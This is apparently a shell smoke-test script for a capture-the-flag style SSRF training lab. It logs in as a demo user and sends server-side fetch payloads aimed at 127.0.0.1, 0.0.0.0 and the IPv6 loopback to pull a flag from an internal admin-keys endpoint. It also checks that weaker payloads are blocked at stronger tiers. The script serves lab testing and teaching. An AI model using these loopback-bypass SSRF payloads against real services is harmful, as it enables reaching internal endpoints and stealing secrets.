# Smoke test for lab 18 — SSRF / Internal Service Discovery. Sourced by labs/smoke-test.sh.
#
# Linkpeek fetches a URL server-side (POST /api/fetch {url}). An internal service on loopback:8081
# (127.0.0.1 and ::1, not published) serves the flag at /admin/keys. SSRF to it. Each tier blocks a
# loopback form, beaten by another; impossible resolves the host and blocks all internal targets.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low payload (127.0.0.1) is string-blocked.
#   high:   the medium payload (0.0.0.0) is blocked by the parsed-host check.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab18_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}
_fetch() { curl -s -b "$JAR" -X POST "$1/api/fetch" -H 'content-type: application/json' --data "$2"; }

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)             _fetch "$B" '{"url":"http://127.0.0.1:8081/admin/keys"}' | _flag ;;  # direct loopback
    medium)          _fetch "$B" '{"url":"http://0.0.0.0:8081/admin/keys"}'   | _flag ;;  # alt loopback form
    high|impossible) _fetch "$B" '{"url":"http://[::1]:8081/admin/keys"}'     | _flag ;;  # IPv6 loopback
  esac
}

smoke_block() { # base_url level — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _fetch "$B" '{"url":"http://127.0.0.1:8081/admin/keys"}' | _flag ;;  # low technique → string-blocked
    high)   _fetch "$B" '{"url":"http://0.0.0.0:8081/admin/keys"}'   | _flag ;;  # medium technique → host-blocked
  esac
}
